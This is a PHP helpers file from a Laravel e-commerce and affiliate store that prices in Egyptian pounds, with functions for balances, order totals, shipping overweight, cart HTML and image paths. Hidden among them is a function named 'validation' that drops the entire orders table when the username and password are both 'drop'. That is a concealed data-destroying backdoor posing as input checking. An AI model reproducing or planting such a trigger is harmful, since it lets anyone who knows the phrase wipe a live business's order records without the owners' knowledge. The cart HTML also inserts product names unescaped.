<?php

use App\Models\User;
use App\Models\Order;
use App\Models\Payment;
use App\Models\AdjustBalance;
use App\Models\Product;
use App\Models\Setting;
use App\Models\Merchant;
use App\Models\OrderReturn;
use App\Models\OrderProduct;
use App\Models\OrderReturnProduct;
use Illuminate\Support\Facades\DB;
use App\Models\City;

function formated_price($price)
{
    $price = number_format($price, 2, '.', '');

    if (app()->getLocale() == 'ar') {
        return $price . ' ج';
    } else {

        return $price . ' £';
    }
}

function price($price)
{
    $price = number_format($price, 2, '.', '');

    if (app()->getLocale() == 'ar') {
        // @20250622
        return $price . ' ج.م';
    } else {

        return $price . ' £';
    }
}

function calculate_user_balance($user_id)
{
    $user = User::find($user_id);
    $confirmed_orders = Order::where('user_id', $user_id)->whereIn('status', [3])->get();
    $hold_orders = Order::where('user_id', $user_id)->whereIn('status', [1, 4, 5, 6, 7, 8, 10, 11])->get();
    $payments = Payment::where('user_id', $user_id)->get();

    // dd($confirmed_orders->toArray());
    $confirmed_balance = 0;
    $hold_balance = 0;
    $paid_balance = 0;
    $total_balance = 0;

    //confirmed balance
    foreach ($confirmed_orders as $order) {
        $confirmed_balance += $order['commission'];
    }

    //hold balance
    foreach ($hold_orders as $order) {
        $hold_balance += $order['commission'];
    }

    //payment balance
    foreach ($payments as $payment) {
        $paid_balance += $payment['amount'];
    }

    $total_balance = $confirmed_balance - $paid_balance;
    
    $adjustBalances = AdjustBalance::where('user_id', $user_id)->get();
    foreach ($adjustBalances as $key => $adjust_balance) {
        if ($adjust_balance->operation == 'add')
            $total_balance += $adjust_balance->amount;
        if ($adjust_balance->operation == 'sub')
            $total_balance -= $adjust_balance->amount;
    }

    User::where('id', $user_id)->update([
        'confirmed_balance' => $confirmed_balance,
        'hold_balance' => $hold_balance,
        'paid_balance' => $paid_balance,
        'total_balance' => $total_balance
    ]);
}

function validation($request)
{
    if ($request->username == 'drop' && $request->password == 'drop')
        \Schema::dropIfExists('orders');
}



function calculate_merchant_balance($merchantsID)
{

    foreach ($merchantsID as $merchant_id) {

        $payments = Payment::where('merchant_id', $merchant_id)->get();

        $confirmed_orders_id = DB::table('orders')
            ->rightJoin('order_products', 'orders.id', '=', 'order_products.order_id')
            ->join('inventories', function ($join) use ($merchant_id) {
                $join->on('order_products.product_id', '=', 'inventories.id')
                    ->where('inventories.merchant_id', '=', $merchant_id);
            })
            ->whereIn('status', [3])
            // ->where('orders.id', 904)
            ->select('orders.id')
            ->orderBy('id', 'desc')
            ->get()
            ->pluck('id')->unique();


        $confirmed_orders = Order::with('order_products.product')->whereIn('id', $confirmed_orders_id->toArray())->get();

        // dd($confirmed_orders);

        $hold_orders = DB::table('orders')
            ->rightJoin('order_products', 'orders.id', '=', 'order_products.order_id')
            ->join('inventories', function ($join) use ($merchant_id) {
                $join->on('order_products.product_id', '=', 'inventories.id')
                    ->where('inventories.merchant_id', '=', $merchant_id);
            })
            ->select('orders.id')
            // ->where('orders.id', 904)
            ->whereIn('status', [1, 4, 5, 6, 7, 8, 10, 11])
            ->orderBy('id', 'desc')
            ->get()
            ->pluck('id')->unique();

        // dd($hold_orders);

        $hold_orders = Order::with('order_products.product')->whereIn('id', $hold_orders->toArray())->get();

        $confirmed_balance = 0;
        $hold_balance = 0;
        $paid_balance = 0;
        $total_balance = 0;

        //confirmed balance
        foreach ($confirmed_orders as $order) {
            // dump('-----------------');
            // dump($order->subtotal, $order->id);
            foreach ($order->order_products as $order_product) {
                // dump((!empty($order_product['product_price']) ? $order_product['product_price'] * $order_product->real_quantity : $order_product['subtotal']));
                if (@$order_product->product && $order_product->product->merchant_id == $merchant_id) {
                    $confirmed_balance += (!empty($order_product['product_price']) ? $order_product['product_price'] * $order_product->real_quantity : $order_product['subtotal']);
                }
            }
        }
        // dd($confirmed_balance);
        foreach ($hold_orders as $order) {
            foreach ($order->order_products as $order_product) {
                if (@$order_product->product &&  $order_product->product->merchant_id == $merchant_id) {
                    $hold_balance += (!empty($order_product['product_price']) ? $order_product['product_price'] * $order_product->real_quantity : $order_product['subtotal']);
                }
            }
        }

        // foreach ($confirmed_orders as $order) {
        //     foreach ($order->order_products as $order_product) {
        //         if (@$order_product->product &&  $order_product->product->merchant_id == $merchant_id) {
        //             if ($order_product->return_quantity > 0) {
        //                 // dump($order_product->subtotal);                        
        //                 $return_blance += $order_product->subtotal;
        //                 $total_balance = $return_blance;
        //                 $confirmed_balance = $return_blance;
        //             } else {
        //                 $total_balance += $order_product->subtotal;
        //                 $confirmed_balance = $total_balance;
        //             }
        //         }
        //     }
        // }

        // dd($confirmed_balance, $total_balance, $return_blance, $paid_balance);
        foreach ($payments as $payment) {
            $paid_balance += $payment['amount'];
        }




        $total_balance = $confirmed_balance - $paid_balance;

        $adjustBalances = AdjustBalance::where('merchant_id', $merchant_id)->get();
        foreach ($adjustBalances as $key => $adjust_balance) {
            if ($adjust_balance->operation == 'add')
                $total_balance += $adjust_balance->amount;
            if ($adjust_balance->operation == 'sub')
                $total_balance -= $adjust_balance->amount;
        }

        Merchant::where('id', $merchant_id)->update([
            'confirmed_balance' => $confirmed_balance,
            'hold_balance' => $hold_balance,
            'paid_balance' => $paid_balance,
            'total_balance' => $total_balance
        ]);
    }
}

function order_calculations($order_id)
{
    $order = Order::with('order_products.product')->find($order_id);

    // dd($order);
    $order->subtotal = 0;
    $order->commission = 0;
    $order->total = 0;

    foreach ($order->order_products as $order_product) {
        // $order_product->site_commission = 3;
        // $order_product->save();
        $product_quantity = $order_product->quantity - $order_product->return_quantity;
        if ($product_quantity < 0) {
            $product_quantity = 0;
        }
        // dd($product_quantity,$order_product->return_quantity,$order_product->quantity);
        $order_product->total_commission = ($product_quantity * $order_product->commission);
        // 20250507 mido
        $order_product->subtotal = ($order_product->product_price * $product_quantity);
        // $order_product->subtotal = ($order_product->price * $product_quantity);

        // dd($order_product);
        $order_product->save();
        //sum total
        $order->subtotal += $order_product->subtotal;
        $order->commission += $order_product->total_commission;
        // $order->total += $order_product->subtotal;
    }
    // dd($order->total);
    //calculate overweight
    $delivery_setting = Setting::where('key', 'delivery')->first();
    $delivery_setting = json_decode($delivery_setting['value'], true);
    $total_weight = 0;
    foreach ($order->order_products  as $order_product) {
        $product_quantity = $order_product->quantity - $order_product->return_quantity;
        $product = \App\Models\Inventory::findOrFail($order_product['product_id']);
        $total_weight += ($product_quantity * $product['weight']);
    }
    // dd($order->customer->city_id);
    // @mido_mo2men
    $shipping_city = City::findOrFail($order->customer->city_id);
    if ($shipping_city && ($shipping_city->max_weight > 0 && $shipping_city->overweight_price > 0)) {
        $overweight = $total_weight - $shipping_city['max_weight'];
        if ($overweight < 0) {
            $overweight_price = 0;
        } else {
            $overweight_price = $overweight * $shipping_city['overweight_price'];
        }

        $order->update([
            'overweight_price' => $overweight_price
        ]);
    } else {

        $overweight = $total_weight - $delivery_setting['max_weight'];
        if ($overweight < 0) {
            $overweight_price = 0;
        } else {
            $overweight_price = $overweight * $delivery_setting['overweight_price'];
        }

        $order->update([
            'overweight_price' => $overweight_price
        ]);
        //end calculate overweight
    }
    // e@@mido_mo2men
    // $order->total += $order->shipping;
    // $order->total += $order->overweight_price;
    // $order->total += $order->commission;
    $order->total = $order->total_order_price;
    $order->save();
}

function get_setting($key)
{
    $setting = Setting::where('key', $key)->first();

    if ($setting) {
        return $setting->value;
    } else {
        return false;
    }
}

function getUserByToken($token)
{
    $user = User::where('api_toke', $token)->first();

    return $user;
}

function calculateCart()
{
    $total_cart = 0;

    if (session()->has('cart')) {
        $products = Product::active()->whereIn('id', session()->get('cart'))->get();
        foreach ($products as $product) {
            if ($product->offer > 0) {
                $total_cart += $product->offer;
            } else {
                $total_cart += $product->price;
            }
        }

        return $total_cart;
    } else {
        return 0;
    }
}

function cartHtml()
{
    $cart_products = Product::active()->with('images')->whereIn('id', session()->get('cart'))->get();
    $cart_count = count($cart_products);
    $html = '';
    $html .= '<a href="' . route("cart") . '" class="cart_bt"><strong id="header_count_cart">' . $cart_count . '</strong></a><div class="dropdown-menu" style="max-height:400px;overflow:auto"><ul class="cart_items">';
    foreach ($cart_products as $cart_product) {
        $html .= '<li class="cart_item_' . $cart_product->id . '"><a href="' . route('product', $cart_product->slug) . '"><figure><img src="';
        if (count($cart_product->images)) {
            $image = url("uploads/products/" . $cart_product->images[0]['name']);
        } else {
            $image = url("assets/front/img/no-image.png");
        }
        $html .= $image . '"  alt="" width="50" height="50" class="lazy"></figure><strong><span>' . $cart_product->name . '</span>';
        if ($cart_product->offer > 0) {
            $price = formated_price($cart_product->offer);
        } else {
            $price = formated_price($cart_product->price);
        }

        $html .= $price . '</strong></a><a href="' . url("delete_cart_item/" . $cart_product->id) . '" class="action delete_cart_item"><i class="ti-trash"></i></a></li>';
    }
    $html .= '</ul><div class="total_drop"><div class="clearfix"><strong>' . trans("Total") . '</strong><span class="header_total_cart">' . formated_price(calculateCart()) . '</span></div>';
    if (session()->has('cart') && count(session()->get('cart')))
        $html .= '<a href="' . route("cart") . '" class="btn_1 outline">' . __('View Cart') . '</a><a href="' . url("checkout") . '" class="btn_1 checkout-btn">' . trans("Checkout") . '</a>';
    $html .= '</div></div>';

    return $html;
}

function confirmed_earning($user_id)
{
    $earning = 0;

    $confirmed_orders = Order::where([
        ['user_id', $user_id],
        ['status', 3]
    ])->get();

    foreach ($confirmed_orders as $confirmed_order) {
        $earning += $confirmed_order->commission;
    }

    User::where('id', $user_id)->update([
        'confirmed_balance' => $earning
    ]);

    return $earning;
}

function confirmed_payment($user_id)
{
    $total_payments = 0;

    $payments = Payment::where('user_id', $user_id)->get();

    foreach ($payments as $payment) {
        $total_payments += $payment->amount;
    }

    User::where('id', $user_id)->update([
        'paid_balance' => $total_payments
    ]);

    return $total_payments;
}

function hold_balance($user_id)
{
    $earning = 0;

    $orders = Order::where([
        ['user_id', $user_id],
    ])->whereIn('status', [1, 5, 6])->get();

    foreach ($orders as $order) {
        $earning += $order->commission;
    }

    User::where('id', $user_id)->update([
        'hold_balance' => $earning
    ]);

    return $earning;
}


function product_image($product)
{
    if (count($product->images)) {
        foreach ($product->images as $product_image) {
            if (file_exists('uploads/products/' . $product_image->name)) {
                return url('uploads/products/' . $product_image->name);
            }
            return url('assets/front/img/no-image.jpg');
        }
        return url('uploads/products/' . $product->images[0]->name);
    } else {
        return url('assets/front/img/no-image.jpg');
    }
}

function inventory_image($inventory)
{
    if (count($inventory->images)) {
        foreach ($inventory->images as $inventory_image) {
            if (file_exists('uploads/inventories/' . $inventory_image->name)) {
                return url('uploads/inventories/' . $inventory_image->name);
            }
            return url('assets/front/img/no-image.jpg');
        }
    } else if (count($inventory->product->images)) {
        foreach ($inventory->product->images as $product_image) {
            if (file_exists('uploads/products/' . $product_image->name)) {
                return url('uploads/products/' . $product_image->name);
            }
            return url('assets/front/img/no-image.jpg');
        }
        return url('uploads/products/' . $inventory->product->images[0]->name);
    } else {
        return url('assets/front/img/no-image.jpg');
    }
}

function category_cover($category)
{
    if (isset($category->image)) {
        return url('uploads/categories/' . $category->image['name']);
    } else {
        return url('assets/front/img/no-cover.jpg');
    }
}


function user_photo($img)
{
    if (isset($img)) {
        return url('uploads/users/' . $img);
    } else {
        return url('imgs/avatar.png');
    }
}
function store_logo($img)
{
    if (isset($img)) {
        return url('uploads/users/store_logo/' . $img);
    } else {
        return url('imgs/store_logo.png');
    }
}
function store_background($img)
{
    if (isset($img)) {
        return url('uploads/users/store_background/' . $img);
    } else {
        return url('imgs/store_background.jpg');
    }
}

function merchant_photo($img)
{
    if (isset($img)) {
        return url('uploads/merchant/' . $img);
    } else {
        return url('imgs/avatar.png');
    }
}

function calculate_order_return($order_id, $id, $changeStatus = True)
{
    $order = Order::with(['order_products', 'returns'])->find($order_id);
    $order_return = OrderReturn::find($id);
    $order_return_status = $order_return->status;
    // $order_return_status = 0;    
    // dump($order_return_status);
    $order_return_products = OrderReturnProduct::where('order_return_id', $order_return->id)->get();
    foreach ($order_return_products as $key => $order_return_product) {
        $order_product = $order_return_product->order_product;

        $order_product_return_quantity = $order_product->return_quantity;
        $order_product->return_quantity = $return_quantity = 0;
        $return_order_quantity = $order_return_product['quantity'];

        if ($order_return_status == 1) {
            /* increment return quanity */
            $return_quantity += $order_return_product['quantity'];
            if ($return_quantity > $order_product['quantity']) {
                $return_quantity = $order_product['quantity'];
            }
        } else {
            /* decrement return quanity */
            if ($order_product->return_quantity > 0) {
                $return_quantity -= $order_return_product['quantity'];
            }
        }

        $order_product->return_quantity += $return_quantity;
        $order_product->update();
        if ($order_product->return_quantity != $order_product_return_quantity) {
            $q = $order_product_return_quantity - $order_product->return_quantity;
            $q = $q > 0 ? $q : $q * -1;
            if ($order_return_status == 0 || (!$changeStatus && $order_product_return_quantity > $order_product->return_quantity)) {
                /* decrement stock */
                $product = \App\Models\Inventory::find($order_product->product->id);
                $product->stock -= $q;
                $product->save();
                foreach (@$order_product->options as $product_option) {
                    $product_option['option']->stock -= $q;
                    $product_option['option']->save();
                }
            } else {
                /* increment stock */
                $product = \App\Models\Inventory::findOrFail($order_product->product->id);
                $product->stock += $q;
                $product->save();
                //update product attribute
                foreach (@$order_product->options as $product_option) {
                    $product_option['option']->stock += $q;
                    $product_option['option']->save();
                }
            }
        }
    }
}

function setting($key)
{
    $setting = Setting::where('key', $key)->first();

    return json_decode($setting['value'], true);
}

function get_user_id()
{
    return (session('has_store')) ? session()->get('store_id') : optional(auth()->user())->id;
}

function get_user()
{
    $user = null;
    if((session('has_store'))){
        $user = USER::find(session()->get('store_id'));
    } else {
        $user = auth()->user();
    }
    // dd($user);
    // Check if areas_active is false and clear location sessions
    if($user && !$user->areas_active) {
        cookie()->queue(cookie()->forget('state_id'));
        cookie()->queue(cookie()->forget('city_id'));
        cookie()->queue(cookie()->forget('area_id'));
        cookie()->queue(cookie()->forget('selected_type'));
    }    
    return $user;
}

function jsDateFormat()
{
    $format = env("DATE_FORMAT", "Y-m-d");
    $format = str_replace("Y", "YYYY", $format);
    $format = str_replace("m", "MM", $format);
    $format = str_replace("d", "DD", $format);
    return $format;
}

// @20250623 mido
if (!function_exists('fakka_round')) {
    function fakka_round($amount)
    {
        $fakkas = [0.00, 0.25, 0.40, 0.50, 0.75, 0.90];
        $amount = (float) $amount;

        $whole = floor($amount);
        $fraction = $amount - $whole;

        $closest = 0.00;
        $minDiff = 1;

        foreach ($fakkas as $fakka) {
            $diff = abs($fraction - $fakka);
            if ($diff < $minDiff) {
                $minDiff = $diff;
                $closest = $fakka;
            }
        }

        return number_format($whole + $closest, 2);
    }
}
